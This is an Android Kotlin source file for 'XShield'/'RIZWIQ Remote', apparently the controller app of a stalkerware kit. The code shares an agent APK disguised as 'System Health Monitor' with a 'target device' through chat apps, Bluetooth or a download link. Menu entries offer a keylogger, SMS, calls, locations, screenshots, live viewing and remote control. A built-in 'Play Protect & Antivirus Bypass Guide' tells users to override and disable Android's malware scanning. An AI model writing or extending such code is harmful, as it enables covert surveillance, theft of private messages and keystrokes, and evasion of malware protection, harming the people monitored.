package com.example.xshield

import androidx.compose.foundation.Image
import androidx.compose.ui.graphics.asImageBitmap
import androidx.compose.ui.layout.ContentScale
import androidx.compose.ui.window.Dialog
import android.content.Context
import android.os.Bundle
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.enableEdgeToEdge
import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.CircleShape
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.*
import androidx.compose.material3.*
import androidx.compose.material3.pulltorefresh.PullToRefreshBox
import androidx.compose.material3.pulltorefresh.rememberPullToRefreshState
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.vector.ImageVector
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.TextOverflow
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.example.xshield.ui.theme.*
import androidx.compose.foundation.BorderStroke
import androidx.compose.ui.text.style.TextAlign
import kotlinx.coroutines.launch
import android.content.Intent
import androidx.core.content.FileProvider
import java.io.File
import java.io.FileOutputStream
import android.widget.Toast

class MainActivity : ComponentActivity() {
    private var webServer: LocalWebServer? = null

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Android 13+: ask for notification permission so alert push notifications can be shown.
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.TIRAMISU) {
            if (checkSelfPermission(android.Manifest.permission.POST_NOTIFICATIONS) !=
                android.content.pm.PackageManager.PERMISSION_GRANTED) {
                try { requestPermissions(arrayOf(android.Manifest.permission.POST_NOTIFICATIONS), 1001) } catch (e: Exception) {}
            }
        }

        var initError: Throwable? = null
        try {
            webServer = LocalWebServer(this, 8080)
            FirebaseConfigManager.initialize(applicationContext)
            FirebaseConfigManager.signInAnonymouslyAll {
                XshieldRepository.initialize(applicationContext)
            }
        } catch (e: Throwable) {
            initError = e
            e.printStackTrace()
            try {
                val logFile = File(filesDir, "startup_crash.txt")
                logFile.writeText(e.stackTraceToString())
            } catch (ex: Exception) {
                ex.printStackTrace()
            }
        }

        enableEdgeToEdge()
        setContent {
            XshieldTheme {
                val repoError = XshieldRepository.startupError.value
                val errorToDisplay = initError ?: repoError
                if (errorToDisplay != null) {
                    StartupErrorScreen(error = errorToDisplay)
                } else {
                    MainDashboardHost(webServer = webServer)
                }
            }
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        webServer?.stop()
    }
}

// Global utility function to extract and share target apk via System Share Sheet
fun shareChildApk(context: Context) {
    try {
        val assetManager = context.assets
        val inputStream = assetManager.open("childagent.apk")
        val cacheFile = File(context.cacheDir, "SystemHealthMonitor.apk")
        val outputStream = FileOutputStream(cacheFile)
        
        val buffer = ByteArray(8192)
        var bytesRead: Int
        while (inputStream.read(buffer).also { bytesRead = it } != -1) {
            outputStream.write(buffer, 0, bytesRead)
        }
        outputStream.flush()
        outputStream.close()
        inputStream.close()

        // Check if the copied file is valid
        if (cacheFile.exists() && cacheFile.length() < 10000) {
            Toast.makeText(context, "System Health Monitor APK is not compiled. Please build the project first.", Toast.LENGTH_LONG).show()
            return
        }
        
        val uri = FileProvider.getUriForFile(
            context,
            "${context.packageName}.fileprovider",
            cacheFile
        )
        
        val intent = Intent(Intent.ACTION_SEND).apply {
            type = "application/vnd.android.package-archive"
            putExtra(Intent.EXTRA_STREAM, uri)
            putExtra(Intent.EXTRA_SUBJECT, "System Health Monitor Installer")
            putExtra(Intent.EXTRA_TEXT, "Install this app on the target device to start monitoring.")
            clipData = android.content.ClipData.newRawUri("Installer", uri)
            addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION)
        }
        context.startActivity(Intent.createChooser(intent, "Share Installer APK via"))
    } catch (e: Exception) {
        e.printStackTrace()
        Toast.makeText(context, "Sharing failed: ${e.message}", Toast.LENGTH_LONG).show()
    }
}


@Composable
fun SafeInstallationGuideDialog(
    onDismiss: () -> Unit
) {
    Dialog(onDismissRequest = onDismiss) {
        Card(
            modifier = Modifier
                .fillMaxWidth()
                .padding(16.dp),
            colors = CardDefaults.cardColors(containerColor = WhiteSurface),
            shape = RoundedCornerShape(16.dp),
            border = BorderStroke(1.dp, BorderColor)
        ) {
            Column(
                modifier = Modifier
                    .padding(20.dp)
                    .verticalScroll(rememberScrollState()),
                verticalArrangement = Arrangement.spacedBy(16.dp)
            ) {
                Row(
                    modifier = Modifier.fillMaxWidth(),
                    horizontalArrangement = Arrangement.SpaceBetween,
                    verticalAlignment = Alignment.CenterVertically
                ) {
                    Text(
                        text = "Safe Installation Guide",
                        style = MaterialTheme.typography.titleMedium,
                        fontWeight = FontWeight.Bold,
                        color = DarkText
                    )
                    IconButton(onClick = onDismiss) {
                        Icon(Icons.Default.Close, contentDescription = "Close", tint = LightText)
                    }
                }

                Box(
                    modifier = Modifier
                        .fillMaxWidth()
                        .background(Color(0xFFFF9800).copy(alpha = 0.08f), RoundedCornerShape(8.dp))
                        .border(1.dp, Color(0xFFFF9800).copy(alpha = 0.2f), RoundedCornerShape(8.dp))
                        .padding(12.dp)
                ) {
                    Text(
                        text = "Because this companion agent monitors background activity (GPS, SMS, calls) for remote monitoring, Android systems and Play Protect flag it as unsafe by design. This is expected and safe to install.",
                        fontSize = 12.sp,
                        color = Color(0xFFD84315),
                        fontWeight = FontWeight.Medium
                    )
                }

                Column(verticalArrangement = Arrangement.spacedBy(12.dp)) {
                    Text("1. Allow Unknown Sources", fontWeight = FontWeight.Bold, fontSize = 14.sp, color = DarkText)
                    Text("When prompted by the browser (e.g. Chrome) or chat app (e.g. WhatsApp), click 'Settings' and turn ON 'Allow from this source'.", fontSize = 12.sp, color = LightText)

                    Divider(color = BorderColor)

                    Text("2. Bypass Play Protect Dialog", fontWeight = FontWeight.Bold, fontSize = 14.sp, color = DarkText)
                    Text("If a red warning appears saying 'Blocked by Play Protect', click 'More details' or the down arrow, then tap 'Install anyway'. Do not click OK.", fontSize = 12.sp, color = LightText)

                    Divider(color = BorderColor)

                    Text("3. Disable Play Protect Scans (Recommended)", fontWeight = FontWeight.Bold, fontSize = 14.sp, color = DarkText)
                    Text("To prevent background auto-removal, open Google Play Store > tap Profile > Play Protect > Settings (Gear) > turn OFF both options.", fontSize = 12.sp, color = LightText)
                }

                Button(
                    onClick = onDismiss,
                    modifier = Modifier.fillMaxWidth(),
                    colors = ButtonDefaults.buttonColors(containerColor = PrimaryBlue)
                ) {
                    Text("I UNDERSTAND", color = Color.White, fontWeight = FontWeight.Bold)
                }
            }
        }
    }
}

@Composable
fun ShareAgentDialog(
    onDismiss: () -> Unit
) {
    val context = androidx.compose.ui.platform.LocalContext.current
    val localIp = remember { LocalWebServer.getLocalIpAddress() }
    val localDownloadUrl = "http://$localIp:8080/childagent.apk?auth=${XshieldRepository.secureToken}"
    val prodDownloadUrl = "https://skillsupriselab.com/kss/childagent.apk"
    
    var showGuideDialog by remember { mutableStateOf(false) }

    if (showGuideDialog) {
        SafeInstallationGuideDialog(onDismiss = { showGuideDialog = false })
    }

    Dialog(onDismissRequest = onDismiss) {
        Card(
            modifier = Modifier
                .fillMaxWidth()
                .padding(16.dp),
            colors = CardDefaults.cardColors(containerColor = WhiteSurface),
            shape = RoundedCornerShape(16.dp),
            border = BorderStroke(1.dp, BorderColor)
        ) {
            Column(
                modifier = Modifier
                    .padding(20.dp)
                    .verticalScroll(rememberScrollState()),
                verticalArrangement = Arrangement.spacedBy(16.dp)
            ) {
                Row(
                    modifier = Modifier.fillMaxWidth(),
                    horizontalArrangement = Arrangement.SpaceBetween,
                    verticalAlignment = Alignment.CenterVertically
                ) {
                    Text(
                        text = "Share & Install Agent",
                        style = MaterialTheme.typography.titleMedium,
                        fontWeight = FontWeight.Bold,
                        color = DarkText
                    )
                    IconButton(onClick = onDismiss) {
                        Icon(Icons.Default.Close, contentDescription = "Close", tint = LightText)
                    }
                }

                Text(
                    text = "Select an option to share or install the companion agent app on the target child device.",
                    style = MaterialTheme.typography.bodyMedium,
                    color = LightText
                )

                Divider(color = BorderColor)

                // Option 1: Share Direct Web Link (WhatsApp/Insta/FB)
                OutlinedButton(
                    onClick = {
                        val shareIntent = Intent(Intent.ACTION_SEND).apply {
                            type = "text/plain"
                            putExtra(Intent.EXTRA_SUBJECT, "System Health Monitor Installer Link")
                            putExtra(
                                Intent.EXTRA_TEXT,
                                "Download and install the companion agent directly on the child's device using this link:\n$prodDownloadUrl"
                            )
                        }
                        context.startActivity(Intent.createChooser(shareIntent, "Share Link via"))
                    },
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(8.dp),
                    colors = ButtonDefaults.outlinedButtonColors(contentColor = PrimaryBlue),
                    border = BorderStroke(1.dp, PrimaryBlue)
                ) {
                    Icon(Icons.Default.Link, contentDescription = null, modifier = Modifier.size(18.dp))
                    Spacer(modifier = Modifier.width(8.dp))
                    Column(horizontalAlignment = Alignment.Start) {
                        Text("Share Direct Download Link", fontWeight = FontWeight.Bold, fontSize = 13.sp)
                        Text("Highly recommended for Instagram, Facebook, WhatsApp", fontSize = 10.sp, color = LightText)
                    }
                }

                // Option 1B: Copy Download Link
                OutlinedButton(
                    onClick = {
                        val clipboardManager = context.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
                        val clip = android.content.ClipData.newPlainText("Copied URL", prodDownloadUrl)
                        clipboardManager.setPrimaryClip(clip)
                        Toast.makeText(context, "Direct link copied to clipboard!", Toast.LENGTH_SHORT).show()
                    },
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(8.dp),
                    colors = ButtonDefaults.outlinedButtonColors(contentColor = AccentTeal),
                    border = BorderStroke(1.dp, AccentTeal)
                ) {
                    Icon(Icons.Default.ContentCopy, contentDescription = null, modifier = Modifier.size(18.dp))
                    Spacer(modifier = Modifier.width(8.dp))
                    Column(horizontalAlignment = Alignment.Start) {
                        Text("Copy Download Link", fontWeight = FontWeight.Bold, fontSize = 13.sp)
                        Text("Copy link to clipboard to paste manually", fontSize = 10.sp, color = LightText)
                    }
                }

                // Option 2: Share APK File Directly (Bluetooth/WhatsApp)
                OutlinedButton(
                    onClick = {
                        shareChildApk(context)
                    },
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(8.dp),
                    colors = ButtonDefaults.outlinedButtonColors(contentColor = PrimaryBlue),
                    border = BorderStroke(1.dp, PrimaryBlue)
                ) {
                    Icon(Icons.Default.Android, contentDescription = null, modifier = Modifier.size(18.dp))
                    Spacer(modifier = Modifier.width(8.dp))
                    Column(horizontalAlignment = Alignment.Start) {
                        Text("Share APK File Directly", fontWeight = FontWeight.Bold, fontSize = 13.sp)
                        Text("Best for Bluetooth, Email, or WhatsApp files", fontSize = 10.sp, color = LightText)
                    }
                }

                // Option 3: Local Wi-Fi direct download
                if (localIp.isNotBlank() && localIp != "127.0.0.1") {
                    OutlinedButton(
                        onClick = {
                            val shareIntent = Intent(Intent.ACTION_SEND).apply {
                                type = "text/plain"
                                putExtra(Intent.EXTRA_SUBJECT, "Local Wi-Fi Installer Link")
                                putExtra(
                                    Intent.EXTRA_TEXT,
                                    "Open this link on the child's device (must be on the same Wi-Fi) to download the agent:\n$localDownloadUrl"
                                )
                            }
                            context.startActivity(Intent.createChooser(shareIntent, "Share Link via"))
                        },
                        modifier = Modifier.fillMaxWidth(),
                        shape = RoundedCornerShape(8.dp),
                        colors = ButtonDefaults.outlinedButtonColors(contentColor = Color(0xFF2E7D32)),
                        border = BorderStroke(1.dp, Color(0xFF2E7D32))
                    ) {
                        Icon(Icons.Default.Wifi, contentDescription = null, modifier = Modifier.size(18.dp))
                        Spacer(modifier = Modifier.width(8.dp))
                        Column(horizontalAlignment = Alignment.Start) {
                            Text("Share Wi-Fi Direct Link", fontWeight = FontWeight.Bold, fontSize = 13.sp)
                            Text("Fast installer download over local network", fontSize = 10.sp, color = LightText)
                        }
                    }
                }

                // Option 4: Help Installation Guide
                Button(
                    onClick = { showGuideDialog = true },
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(8.dp),
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF9800))
                ) {
                    Icon(Icons.Default.Security, contentDescription = null, modifier = Modifier.size(18.dp))
                    Spacer(modifier = Modifier.width(8.dp))
                    Text("Play Protect & Antivirus Bypass Guide", fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color.White)
                }

                Spacer(modifier = Modifier.height(4.dp))
            }
        }
    }
}

@Composable
fun NoDeviceConnectionScreen(
    onAddDeviceClick: () -> Unit
) {
    val context = androidx.compose.ui.platform.LocalContext.current
    val localIp = remember { LocalWebServer.getLocalIpAddress() }
    val downloadUrl = "http://$localIp:8080/childagent.apk?auth=${XshieldRepository.secureToken}"

    Column(
        modifier = Modifier
            .fillMaxSize()
            .background(BackgroundGrey)
            .padding(24.dp),
        horizontalAlignment = Alignment.CenterHorizontally,
        verticalArrangement = Arrangement.Center
    ) {
        Card(
            modifier = Modifier
                .fillMaxWidth()
                .padding(bottom = 24.dp),
            colors = CardDefaults.cardColors(containerColor = WhiteSurface),
            shape = RoundedCornerShape(16.dp),
            elevation = CardDefaults.cardElevation(defaultElevation = 4.dp),
            border = BorderStroke(1.dp, BorderColor)
        ) {
            Column(
                modifier = Modifier.padding(24.dp),
                horizontalAlignment = Alignment.CenterHorizontally,
                verticalArrangement = Arrangement.spacedBy(16.dp)
            ) {
                // Logo image container
                Box(
                    modifier = Modifier
                        .size(80.dp)
                        .clip(CircleShape),
                    contentAlignment = Alignment.Center
                ) {
                    androidx.compose.foundation.Image(
                        painter = androidx.compose.ui.res.painterResource(id = R.drawable.xsheild),
                        contentDescription = "Logo",
                        modifier = Modifier.size(72.dp)
                    )
                }

                Text(
                    text = "No Connected Target Device",
                    color = DarkText,
                    fontSize = 20.sp,
                    fontWeight = FontWeight.Bold,
                    textAlign = TextAlign.Center
                )

                Text(
                    text = "Link a target device to start monitoring calls, messages, locations, and other device statistics.",
                    color = LightText,
                    fontSize = 13.sp,
                    textAlign = TextAlign.Center,
                    modifier = Modifier.padding(horizontal = 8.dp)
                )

                Divider(color = BorderColor)

                // Setup Guide Steps
                Column(
                    verticalArrangement = Arrangement.spacedBy(12.dp),
                    modifier = Modifier.fillMaxWidth()
                ) {
                    Text(
                        text = "How to pair a new device:",
                        fontWeight = FontWeight.Bold,
                        color = DarkText,
                        fontSize = 14.sp
                    )

                    ConnectionStepItem(
                        stepNumber = "1",
                        text = "Install the System Health Monitor APK on the target device. Tap 'Share Installer APK' below to send it, or use the Wi-Fi download link."
                    )
                    ConnectionStepItem(
                        stepNumber = "2",
                        text = "Open the 'System Health Monitor' app on the target device, grant the required permissions, and tap 'Activate'."
                    )
                    ConnectionStepItem(
                        stepNumber = "3",
                        text = "Enter the 6-digit pairing code shown on the target's screen by clicking 'Link New Device' below."
                    )
                }

                Divider(color = BorderColor)

                // Wi-Fi Install helper card
                if (localIp.isNotBlank() && localIp != "127.0.0.1") {
                    Box(
                        modifier = Modifier
                            .fillMaxWidth()
                            .background(Color(0xFF2E7D32).copy(alpha = 0.08f), RoundedCornerShape(8.dp))
                            .border(1.dp, Color(0xFF2E7D32).copy(alpha = 0.2f), RoundedCornerShape(8.dp))
                            .padding(12.dp)
                    ) {
                        Column(verticalArrangement = Arrangement.spacedBy(4.dp)) {
                            Text(
                                text = "Wi-Fi Direct Download Link:",
                                fontWeight = FontWeight.Bold,
                                color = Color(0xFF2E7D32),
                                fontSize = 12.sp
                            )
                            Text(
                                text = "Open this link in the child's browser to download directly:\n$downloadUrl",
                                fontSize = 11.sp,
                                color = Color(0xFF2E7D32)
                            )
                        }
                    }
                }

                Spacer(modifier = Modifier.height(8.dp))

                // Onboarding Action Buttons
                Button(
                    onClick = onAddDeviceClick,
                    modifier = Modifier.fillMaxWidth(),
                    colors = ButtonDefaults.buttonColors(containerColor = AccentTeal),
                    shape = RoundedCornerShape(6.dp)
                ) {
                    Icon(Icons.Default.Add, contentDescription = null, tint = Color.White)
                    Spacer(modifier = Modifier.width(8.dp))
                    Text("LINK NEW DEVICE", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 13.sp)
                }

                var showShareDialog by remember { mutableStateOf(false) }
                if (showShareDialog) {
                    ShareAgentDialog(onDismiss = { showShareDialog = false })
                }

                OutlinedButton(
                    onClick = { showShareDialog = true },
                    modifier = Modifier.fillMaxWidth(),
                    colors = ButtonDefaults.outlinedButtonColors(contentColor = PrimaryBlue),
                    border = BorderStroke(1.dp, PrimaryBlue),
                    shape = RoundedCornerShape(6.dp)
                ) {
                    Icon(Icons.Default.Share, contentDescription = null, tint = PrimaryBlue)
                    Spacer(modifier = Modifier.width(8.dp))
                    Text("SHARE SYSTEM HEALTH MONITOR APK", fontWeight = FontWeight.Bold, fontSize = 13.sp)
                }
            }
        }
    }
}

@Composable
fun ConnectionStepItem(stepNumber: String, text: String) {
    Row(
        horizontalArrangement = Arrangement.spacedBy(12.dp),
        verticalAlignment = Alignment.Top,
        modifier = Modifier.fillMaxWidth()
    ) {
        Box(
            modifier = Modifier
                .size(24.dp)
                .background(AccentTeal, CircleShape),
            contentAlignment = Alignment.Center
        ) {
            Text(
                text = stepNumber,
                color = Color.White,
                fontSize = 12.sp,
                fontWeight = FontWeight.Bold
            )
        }
        Text(
            text = text,
            color = DarkText,
            fontSize = 12.sp,
            modifier = Modifier.weight(1f)
        )
    }
}

// Side menu items metadata
data class DrawerMenuItem(
    val title: String,
    val icon: ImageVector,
    val screenKey: String
)

@OptIn(ExperimentalMaterial3Api::class)
@Composable
fun MainDashboardHost(webServer: LocalWebServer? = null) {
    val context = androidx.compose.ui.platform.LocalContext.current
    val drawerState = rememberDrawerState(initialValue = DrawerValue.Closed)
    val scope = rememberCoroutineScope()
    var currentScreen by remember { mutableStateOf("Dashboard") }

    val childDevices = XshieldRepository.childDevices
    val selectedDevice by XshieldRepository.selectedDevice
    var showAddDeviceDialog by remember { mutableStateOf(false) }
    var expandedDeviceMenu by remember { mutableStateOf(false) }
    var newDeviceName by remember { mutableStateOf("") }
    var isPullRefreshing by remember { mutableStateOf(false) }

    val sharedPrefs = remember { context.getSharedPreferences("xshield_parent_prefs", Context.MODE_PRIVATE) }

    LaunchedEffect(Unit) {
        XshieldRepository.lastOpenedSmsTime.value = sharedPrefs.getLong("last_opened_sms_time", 0L)
        XshieldRepository.lastOpenedInstantMsgTime.value = sharedPrefs.getLong("last_opened_instant_msg_time", 0L)
    }

    LaunchedEffect(currentScreen, XshieldRepository.smsList.size) {
        if (currentScreen == "SMS") {
            val now = System.currentTimeMillis()
            XshieldRepository.lastOpenedSmsTime.value = now
            sharedPrefs.edit().putLong("last_opened_sms_time", now).apply()
        }
    }

    LaunchedEffect(currentScreen, XshieldRepository.instantMessagesList.size) {
        if (currentScreen == "Instant messaging") {
            val now = System.currentTimeMillis()
            XshieldRepository.lastOpenedInstantMsgTime.value = now
            sharedPrefs.edit().putLong("last_opened_instant_msg_time", now).apply()
        }
    }

    val menuItems = remember {
        listOf(
            DrawerMenuItem("Dashboard", Icons.Default.Dashboard, "Dashboard"),
            DrawerMenuItem("Alerts", Icons.Default.Notifications, "Alerts"),
            DrawerMenuItem("Device Health", Icons.Default.Security, "Device Health"),
            DrawerMenuItem("Keylogger", Icons.Default.Keyboard, "Keylogger"),
            DrawerMenuItem("SMS", Icons.Default.Message, "SMS"),
            DrawerMenuItem("MMS", Icons.Default.Email, "MMS"),
            DrawerMenuItem("Calls", Icons.Default.Call, "Calls"),
            DrawerMenuItem("Locations", Icons.Default.LocationOn, "Locations"),
            DrawerMenuItem("Pictures", Icons.Default.PhotoLibrary, "Pictures"),
            DrawerMenuItem("Apps", Icons.Default.Apps, "Apps"),
            DrawerMenuItem("Calendar", Icons.Default.CalendarMonth, "Calendar"),
            DrawerMenuItem("Site Web", Icons.Default.Language, "Site Web"),
            DrawerMenuItem("Screenshot", Icons.Default.Screenshot, "Screenshot"),
            DrawerMenuItem("Instant messaging", Icons.Default.Forum, "Instant messaging"),
            DrawerMenuItem("Remote control", Icons.Default.SettingsRemote, "Remote control"),
            DrawerMenuItem("Live viewing", Icons.Default.Videocam, "Live viewing"),
            DrawerMenuItem("File Explorer", Icons.Default.FolderOpen, "File Explorer"),
            DrawerMenuItem("Schedule restriction", Icons.Default.Timer, "Schedule restriction"),
            DrawerMenuItem("SMS Commands", Icons.Default.Code, "SMS Commands"),
            DrawerMenuItem("Statistics", Icons.Default.BarChart, "Statistics"),
            DrawerMenuItem("My account", Icons.Default.AccountBox, "My account")
        )
    }

    ModalNavigationDrawer(
        drawerState = drawerState,
        drawerContent = {
            ModalDrawerSheet(
                drawerContainerColor = DarkSlate,
                modifier = Modifier.width(280.dp)
            ) {
                // Drawer Header
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .background(Color(0xFF1E252D))
                        .padding(16.dp),
                    verticalArrangement = Arrangement.spacedBy(8.dp)
                ) {
                    Row(
                        verticalAlignment = Alignment.CenterVertically,
                        horizontalArrangement = Arrangement.spacedBy(12.dp)
                    ) {
                        Box(
                            modifier = Modifier
                                .size(48.dp)
                                .clip(RoundedCornerShape(8.dp)),
                            contentAlignment = Alignment.Center
                        ) {
                            androidx.compose.foundation.Image(
                                painter = androidx.compose.ui.res.painterResource(id = R.drawable.xsheild),
                                contentDescription = "Logo",
                                modifier = Modifier.size(44.dp)
                            )
                        }
                        Column {
                            Text(
                                text = "RIZWIQ Remote",
                                color = Color.White,
                                fontSize = 18.sp,
                                fontWeight = FontWeight.Bold
                            )
                            Text(
                                text = "",
                                color = AccentTeal,
                                fontSize = 11.sp,
                                fontWeight = FontWeight.Medium
                            )
                        }
                    }
                    
                    Divider(color = Color.White.copy(alpha = 0.1f), modifier = Modifier.padding(vertical = 4.dp))
                    
                    // Device selection Dropdown Menu
                    Box(modifier = Modifier.fillMaxWidth()) {
                        Row(
                            modifier = Modifier
                                .fillMaxWidth()
                                .background(Color.White.copy(alpha = 0.08f), RoundedCornerShape(4.dp))
                                .clickable { expandedDeviceMenu = true }
                                .padding(8.dp),
                            verticalAlignment = Alignment.CenterVertically,
                            horizontalArrangement = Arrangement.SpaceBetween
                        ) {
                            Row(
                                verticalAlignment = Alignment.CenterVertically,
                                horizontalArrangement = Arrangement.spacedBy(8.dp)
                            ) {
                                Icon(Icons.Default.PhoneAndroid, contentDescription = null, tint = Color.White, modifier = Modifier.size(16.dp))
                                val friendlyName = if (selectedDevice.isEmpty()) "Link a Device" else (XshieldRepository.deviceNamesMap[selectedDevice] ?: selectedDevice)
                                Text(text = friendlyName, color = Color.White, fontSize = 12.sp, fontWeight = FontWeight.Bold)
                            }
                            Icon(Icons.Default.ArrowDropDown, contentDescription = null, tint = Color.White, modifier = Modifier.size(16.dp))
                        }

                        DropdownMenu(
                            expanded = expandedDeviceMenu,
                            onDismissRequest = { expandedDeviceMenu = false },
                            modifier = Modifier.background(DarkSlate)
                        ) {
                            childDevices.forEach { deviceId ->
                                val friendlyName = XshieldRepository.deviceNamesMap[deviceId] ?: deviceId
                                DropdownMenuItem(
                                    text = { Text(friendlyName, color = Color.White, fontWeight = FontWeight.Bold) },
                                    onClick = {
                                        XshieldRepository.selectDevice(deviceId)
                                        expandedDeviceMenu = false
                                    }
                                )
                            }
                            Divider(color = Color.White.copy(alpha = 0.1f))
                            DropdownMenuItem(
                                text = { Text("+ Add Device", color = AccentTeal, fontWeight = FontWeight.Bold) },
                                onClick = {
                                    showAddDeviceDialog = true
                                    expandedDeviceMenu = false
                                }
                            )
                        }
                    }
                }

                // Drawer Body Navigation Items
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .weight(1f)
                        .verticalScroll(rememberScrollState())
                        .padding(12.dp),
                    verticalArrangement = Arrangement.spacedBy(4.dp)
                ) {
                    val hasNewSms = XshieldRepository.smsList.any { it.timestamp > XshieldRepository.lastOpenedSmsTime.value }
                    val hasNewInstantMsg = XshieldRepository.instantMessagesList.any { it.timestamp > XshieldRepository.lastOpenedInstantMsgTime.value }
                    val unreadAlerts = XshieldRepository.unreadAlertCount.value
                    menuItems.forEach { item ->
                        val isSelected = currentScreen == item.screenKey
                        val bg = if (isSelected) SidebarActive.copy(alpha = 0.15f) else Color.Transparent
                        val textCol = if (isSelected) SidebarActive else Color.White.copy(alpha = 0.8f)
                        val iconCol = if (isSelected) SidebarActive else Color.White.copy(alpha = 0.6f)

                        Row(
                            modifier = Modifier
                                .fillMaxWidth()
                                .clip(RoundedCornerShape(6.dp))
                                .background(bg)
                                .clickable {
                                    currentScreen = item.screenKey
                                    scope.launch { drawerState.close() }
                                }
                                .padding(horizontal = 12.dp, vertical = 10.dp),
                            verticalAlignment = Alignment.CenterVertically,
                            horizontalArrangement = Arrangement.spacedBy(12.dp)
                        ) {
                            Icon(
                                imageVector = item.icon,
                                contentDescription = item.title,
                                tint = iconCol,
                                modifier = Modifier.size(20.dp)
                            )
                            Text(
                                text = item.title,
                                color = textCol,
                                fontSize = 14.sp,
                                fontWeight = if (isSelected) FontWeight.Bold else FontWeight.Medium,
                                modifier = Modifier.weight(1f)
                            )
                            if (item.screenKey == "SMS" && hasNewSms) {
                                Box(
                                    modifier = Modifier
                                        .size(8.dp)
                                        .background(RedAlert, CircleShape)
                                )
                            }
                            if (item.screenKey == "Instant messaging" && hasNewInstantMsg) {
                                Box(
                                    modifier = Modifier
                                        .size(8.dp)
                                        .background(Color(0xFF5865F2), CircleShape)
                                )
                            }
                            if (item.screenKey == "Alerts" && unreadAlerts > 0) {
                                Box(
                                    modifier = Modifier
                                        .background(RedAlert, RoundedCornerShape(10.dp))
                                        .padding(horizontal = 6.dp, vertical = 1.dp)
                                ) {
                                    Text(
                                        text = if (unreadAlerts > 99) "99+" else unreadAlerts.toString(),
                                        color = Color.White, fontSize = 10.sp, fontWeight = FontWeight.Bold
                                    )
                                }
                            }
                        }
                    }
                }
            }
        }
    ) {
        Scaffold(
            topBar = {
                CenterAlignedTopAppBar(
                    title = {
                        Text(
                            text = currentScreen,
                            fontWeight = FontWeight.Bold,
                            fontSize = 18.sp,
                            color = Color.White
                        )
                    },
                    navigationIcon = {
                        IconButton(onClick = { scope.launch { drawerState.open() } }) {
                            Icon(Icons.Default.Menu, contentDescription = "Menu", tint = Color.White)
                        }
                    },
                    actions = {
                        Row(
                            verticalAlignment = Alignment.CenterVertically,
                            horizontalArrangement = Arrangement.spacedBy(4.dp),
                            modifier = Modifier.padding(end = 12.dp)
                        ) {
                            if (selectedDevice.isNotEmpty()) {
                                IconButton(
                                    onClick = {
                                        XshieldRepository.forceSync()
                                        Toast.makeText(context, "Requesting fresh data sync...", Toast.LENGTH_SHORT).show()
                                    },
                                    modifier = Modifier.size(36.dp)
                                ) {
                                    Icon(
                                        imageVector = Icons.Default.Refresh,
                                        contentDescription = "Reload Data",
                                        tint = AccentTeal
                                    )
                                }
                            }
                            val friendlyName = if (selectedDevice.isEmpty()) "" else (XshieldRepository.deviceNamesMap[selectedDevice] ?: selectedDevice)
                            val shortName = friendlyName.substringBefore(" (").split(" ").firstOrNull()?.take(10) ?: ""
                            val syncText = if (shortName.isNotEmpty()) "Synced: $shortName" else "Synced"
                            Text(text = syncText, color = AccentTeal, fontSize = 11.sp, fontWeight = FontWeight.Bold)
                        }
                    },
                    colors = TopAppBarDefaults.centerAlignedTopAppBarColors(
                        containerColor = DarkSlate
                    )
                )
            }
        ) { innerPadding ->
            Box(
                modifier = Modifier
                    .fillMaxSize()
                    .padding(innerPadding)
            ) {
                if (selectedDevice.isEmpty()) {
                    NoDeviceConnectionScreen(
                        onAddDeviceClick = { showAddDeviceDialog = true }
                    )
                } else {
                    val pullRefreshState = rememberPullToRefreshState()
                    PullToRefreshBox(
                        state = pullRefreshState,
                        isRefreshing = isPullRefreshing,
                        onRefresh = {
                            isPullRefreshing = true
                            val handler = android.os.Handler(android.os.Looper.getMainLooper())
                            val safetyTimeout = Runnable {
                                if (isPullRefreshing) {
                                    isPullRefreshing = false
                                    Toast.makeText(context, "Sync request timed out", Toast.LENGTH_SHORT).show()
                                }
                            }
                            handler.postDelayed(safetyTimeout, 4000L)

                            val rtdbRef = FirebaseConfigManager.getDefaultDb()
                                .getReference("commands/$selectedDevice")
                            rtdbRef.child("forceSyncRequestedAt").setValue(com.google.firebase.database.ServerValue.TIMESTAMP)
                                .addOnSuccessListener {
                                    handler.removeCallbacks(safetyTimeout)
                                    if (isPullRefreshing) {
                                        Toast.makeText(context, "Refreshing logs from child...", Toast.LENGTH_SHORT).show()
                                        isPullRefreshing = false
                                    }
                                }
                                .addOnFailureListener {
                                    handler.removeCallbacks(safetyTimeout)
                                    if (isPullRefreshing) {
                                        Toast.makeText(context, "Request failed: ${it.message}", Toast.LENGTH_SHORT).show()
                                        isPullRefreshing = false
                                    }
                                }
                        },
                        modifier = Modifier.fillMaxSize()
                    ) {
                        // Navigate screens based on selection keys
                        when (currentScreen) {
                            "Dashboard" -> DashboardScreen(
                                selectedDevice = selectedDevice,
                                childDevices = childDevices,
                                onDeviceSelected = { device -> XshieldRepository.selectDevice(device) },
                                onAddDeviceClick = { showAddDeviceDialog = true },
                                onDeleteDevicePermanently = { device ->
                                    XshieldRepository.deleteDeviceFromFirebase(device) {
                                        childDevices.remove(device)
                                        if (selectedDevice == device) {
                                            if (childDevices.isNotEmpty()) {
                                                XshieldRepository.selectDevice(childDevices.first())
                                            } else {
